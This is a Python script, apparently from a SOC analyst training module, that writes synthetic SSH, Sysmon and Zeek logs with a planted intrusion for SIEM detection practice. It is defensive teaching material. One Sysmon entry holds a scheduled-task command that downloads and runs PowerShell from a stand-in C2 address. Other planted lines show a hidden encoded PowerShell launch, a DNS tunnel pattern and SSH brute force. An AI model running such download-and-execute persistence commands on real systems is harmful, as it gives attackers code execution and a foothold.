#!/usr/bin/env python3
"""
gen_logs.py - SOC-200 Module 15 (SIEM Part One).

Deterministic generator for the SYNTHETIC, multi-format telemetry in ../data/.
Everything it emits is FABRICATED, BENIGN-shaped data on RFC1918 / RFC5737
address space only. It reuses the kinds of telemetry from earlier modules
(Windows Sysmon, Linux auth.log, Zeek conn/dns) so you can ingest them into
your own ELK stack and write detections. It contacts NOTHING and ships no real
malware, payload, or C2.

It writes FOUR raw logs in THREE different native formats on purpose, so the
loader (load_to_es.py) has to *parse and normalise* each into one common schema
- that normalisation is a core learning objective of this module:

  ../data/auth.log        Linux sshd syslog  (plain text)   <- modules 07/08
  ../data/sysmon.ndjson   Windows Sysmon EID 1 (JSON lines)  <- modules 02/06
  ../data/zeek_conn.log   Zeek conn.log      (TSV)          <- modules 09/11
  ../data/zeek_dns.log    Zeek dns.log       (TSV)          <- modules 09/11

A single intrusion story is planted across the benign noise, tied to ONE
campaign (attacker uses 203.0.113.0/24, TEST-NET-3):

  * WKSTN-01 (10.10.10.25) - phished endpoint: winword.exe spawns an
    -EncodedCommand PowerShell (T1566/T1059.001), schtasks persistence
    (T1053.005), then an HTTPS beacon (T1071.001) and DNS tunnel (T1071.004).
  * SRV-APP01 - a Linux server hit by SSH brute force then a success for
    svc_backup (T1110 -> valid accounts).

Run:  python3 -I gen_logs.py      # (re)writes the four files in ../data
The committed files in ../data/ are a snapshot produced by this script (seed=200).
Change SEED or the knobs below to make fresh variants for extra practice.
"""
import base64
import json
import os
import random
import string
import time

SEED = 200
rng = random.Random(SEED)

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.normpath(os.path.join(HERE, "..", "data"))
T0 = 1731921000  # 2024-11-18 09:10:00 UTC

# ---- hosts / addresses (RFC1918 internal, RFC5737 "external") --------------
WKSTN1_IP = "10.10.10.25"     # patient zero endpoint (Sysmon + Zeek)
WKSTN2_IP = "10.10.10.30"     # benign contrast workstation
RESOLVER = "10.10.10.53"
SRV_IP = "10.10.10.8"         # SRV-APP01 (brute-force target)
ATTACKER = "203.0.113.77"     # SSH brute force source (TEST-NET-3)
C2 = "203.0.113.50"           # HTTPS beacon / C2 (TEST-NET-3)
WEB = "198.51.100.10"         # benign web endpoint (TEST-NET-2)
NTP = "198.51.100.123"
CDN = "198.51.100.200"

auth_lines = []     # plain syslog text
sysmon_rows = []    # dict -> JSON line
conn_rows = []      # Zeek TSV
dns_rows = []       # Zeek TSV


def syslog_ts(epoch):
    # e.g. "Nov 18 09:11:02" (year is implicit in syslog; loader assumes 2024)
    return time.strftime("%b %d %H:%M:%S", time.gmtime(epoch))


def utc_ts(epoch, frac):
    # Sysmon UtcTime style: "2024-11-18 09:11:05.123"
    return time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(epoch)) + f".{frac:03d}"


def uid():
    return "C" + "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(12))


# =============================================================================
# 1. LINUX auth.log  (sshd syslog)
# =============================================================================
# --- benign: a few normal logons and the odd fat-finger failure -------------
t = T0 + 20
for _ in range(6):
    auth_lines.append((t, f"{syslog_ts(t)} SRV-APP01 sshd[{rng.randint(1000,1999)}]: "
                          f"Accepted publickey for jdoe from {WKSTN2_IP} port {rng.randint(40000,60000)} ssh2"))
    t += rng.uniform(30, 400)
for _ in range(3):
    auth_lines.append((t, f"{syslog_ts(t)} SRV-APP01 sshd[{rng.randint(1000,1999)}]: "
                          f"Failed password for jdoe from {WKSTN2_IP} port {rng.randint(40000,60000)} ssh2"))
    t += rng.uniform(5, 60)

# --- PLANT: SSH brute force from the attacker, then a success (T1110) --------
t = T0 + 90
for _ in range(16):
    user = rng.choice(["root", "admin", "svc_backup", "oracle", "postgres"])
    auth_lines.append((t, f"{syslog_ts(t)} SRV-APP01 sshd[{rng.randint(2000,2999)}]: "
                          f"Failed password for {'invalid user ' if user in ('oracle','postgres') else ''}{user} "
                          f"from {ATTACKER} port {rng.randint(50000,60000)} ssh2"))
    t += rng.uniform(1.0, 4.0)
# the breakthrough
auth_lines.append((t, f"{syslog_ts(t)} SRV-APP01 sshd[2998]: "
                      f"Accepted password for svc_backup from {ATTACKER} port {rng.randint(50000,60000)} ssh2"))

# =============================================================================
# 2. WINDOWS Sysmon  (Event ID 1 - process creation)
# =============================================================================
def sysmon(epoch, frac, image, cmd, parent, user="CORP\\jdoe", computer="WKSTN-01",
           pid=None, ppid=None):
    sysmon_rows.append((epoch, {
        "EventID": 1,
        "UtcTime": utc_ts(epoch, frac),
        "Computer": computer,
        "User": user,
        "ProcessId": pid or rng.randint(2000, 9000),
        "Image": image,
        "CommandLine": cmd,
        "ParentProcessId": ppid or rng.randint(600, 1999),
        "ParentImage": parent,
    }))

# --- benign process creations on WKSTN-01 and WKSTN-02 ----------------------
sysmon(T0 + 5, 112, r"C:\Windows\explorer.exe", r"C:\Windows\Explorer.EXE",
       r"C:\Windows\System32\userinit.exe")
sysmon(T0 + 18, 440, r"C:\Program Files\Google\Chrome\Application\chrome.exe",
       r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --restore',
       r"C:\Windows\explorer.exe")
sysmon(T0 + 60, 900, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
       r"powershell.exe Get-ChildItem C:\Users\jdoe\Documents",
       r"C:\Windows\explorer.exe")
sysmon(T0 + 75, 10, r"C:\Windows\System32\cmd.exe", r"cmd.exe /c ipconfig /all",
       r"C:\Windows\explorer.exe")
sysmon(T0 + 130, 5, r"C:\Windows\System32\svchost.exe",
       r"C:\Windows\system32\svchost.exe -k netsvcs",
       r"C:\Windows\System32\services.exe", computer="WKSTN-02",
       user="CORP\\asmith")

# --- PLANT: phished macro -> encoded PowerShell (T1566 / T1059.001) ----------
payload = base64.b64encode(
    ("IEX (New-Object Net.WebClient); echo this-is-a-benign-lab-string".encode("utf-16-le"))
).decode()
sysmon(T0 + 95, 321, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
       f"powershell.exe -NoP -NonI -W Hidden -EncodedCommand {payload}",
       r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
       pid=6660, ppid=4120)
# --- PLANT: scheduled-task persistence (T1053.005) --------------------------
sysmon(T0 + 150, 50, r"C:\Windows\System32\schtasks.exe",
       r'schtasks.exe /create /sc minute /mo 10 /tn "Updater" '
       r'/tr "powershell -w hidden -nop -c IEX(iwr http://203.0.113.50/u)" /f',
       r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
       pid=6720, ppid=6660)

# =============================================================================
# 3. ZEEK conn.log  (TSV) - beacon + benign
# =============================================================================
# --- PLANT: HTTPS beacon WKSTN-01 -> C2, ~60s, small symmetric (T1071.001) --
t = T0 + 120
for _ in range(40):
    dur = round(rng.uniform(0.15, 0.40), 3)
    ob, rb = rng.randint(180, 240), rng.randint(300, 520)
    conn_rows.append((t, [f"{t:.6f}", uid(), WKSTN1_IP, rng.randint(49152, 60000),
                          C2, 443, "tcp", "ssl", f"{dur}", ob, rb, "SF"]))
    t += 60 + rng.uniform(-5, 5)
# --- benign irregular browsing from WKSTN-02 --------------------------------
t = T0 + 30
for _ in range(18):
    conn_rows.append((t, [f"{t:.6f}", uid(), WKSTN2_IP, rng.randint(49152, 60000),
                          WEB, 443, "tcp", "ssl", f"{round(rng.uniform(0.3,5.0),3)}",
                          rng.randint(400, 3000), rng.randint(14000, 420000), "SF"]))
    t += rng.uniform(4, 300)
# --- benign NTP (periodic-but-known) ----------------------------------------
t = T0 + 10
for _ in range(20):
    conn_rows.append((t, [f"{t:.6f}", uid(), WKSTN2_IP, 123, NTP, 123, "udp", "ntp",
                          "0.001", 48, 48, "SF"]))
    t += 64 + rng.uniform(-0.5, 0.5)

# =============================================================================
# 4. ZEEK dns.log  (TSV) - DNS tunnel + benign CDN/normal
# =============================================================================
# --- PLANT: DNS tunnel WKSTN-01, long high-entropy labels, TXT (T1071.004) --
t = T0 + 125
for _ in range(55):
    label = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz234567")
                    for _ in range(rng.randint(28, 34)))
    dns_rows.append((t, [f"{t:.6f}", uid(), WKSTN1_IP, RESOLVER,
                         f"{label}.t.evil-tun.example", "TXT", "NOERROR",
                         "aGVsbG8tYmVuaWduLWxhYg=="]))
    t += rng.uniform(0.4, 2.2)
# --- benign high-volume CDN: many queries, SHORT low-entropy labels, A ------
t = T0 + 8
for i in range(44):
    dns_rows.append((t, [f"{t:.6f}", uid(), WKSTN2_IP, RESOLVER,
                         f"img{i:03d}.cdn-good.example", "A", "NOERROR", CDN]))
    t += rng.uniform(0.2, 1.4)
# --- benign ordinary lookups ------------------------------------------------
for name in ["www.example.com", "update.example.net", "mail.example.org",
             "portal.example.com", "www.example.com"]:
    t = T0 + rng.randint(0, 1800)
    dns_rows.append((t, [f"{t:.6f}", uid(), WKSTN2_IP, RESOLVER, name, "A",
                         "NOERROR", WEB]))


# ---- writers ----------------------------------------------------------------
ZEEK_HEADERS = {
    "conn": ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p",
             "proto", "service", "duration", "orig_bytes", "resp_bytes", "conn_state"],
    "dns": ["ts", "uid", "id.orig_h", "id.resp_h", "query", "qtype_name",
            "rcode_name", "answers"],
}


def write_zeek(name, rows, header):
    path = os.path.join(OUT, f"zeek_{name}.log")
    data = [r for _, r in sorted(rows, key=lambda x: x[0])]
    with open(path, "w") as f:
        f.write("#separator \\x09\n")
        f.write(f"#path\t{name}\n")
        f.write("#fields\t" + "\t".join(header) + "\n")
        for r in data:
            f.write("\t".join(str(x) for x in r) + "\n")
    print(f"wrote {path}  ({len(data)} rows)")


def write_auth():
    path = os.path.join(OUT, "auth.log")
    data = [line for _, line in sorted(auth_lines, key=lambda x: x[0])]
    with open(path, "w") as f:
        f.write("\n".join(data) + "\n")
    print(f"wrote {path}  ({len(data)} lines)")


def write_sysmon():
    path = os.path.join(OUT, "sysmon.ndjson")
    data = [rec for _, rec in sorted(sysmon_rows, key=lambda x: x[0])]
    with open(path, "w") as f:
        for rec in data:
            f.write(json.dumps(rec) + "\n")
    print(f"wrote {path}  ({len(data)} events)")


if __name__ == "__main__":
    os.makedirs(OUT, exist_ok=True)
    write_auth()
    write_sysmon()
    write_zeek("conn", conn_rows, ZEEK_HEADERS["conn"])
    write_zeek("dns", dns_rows, ZEEK_HEADERS["dns"])
    print("done. load into Elasticsearch with:  python3 -I load_to_es.py")
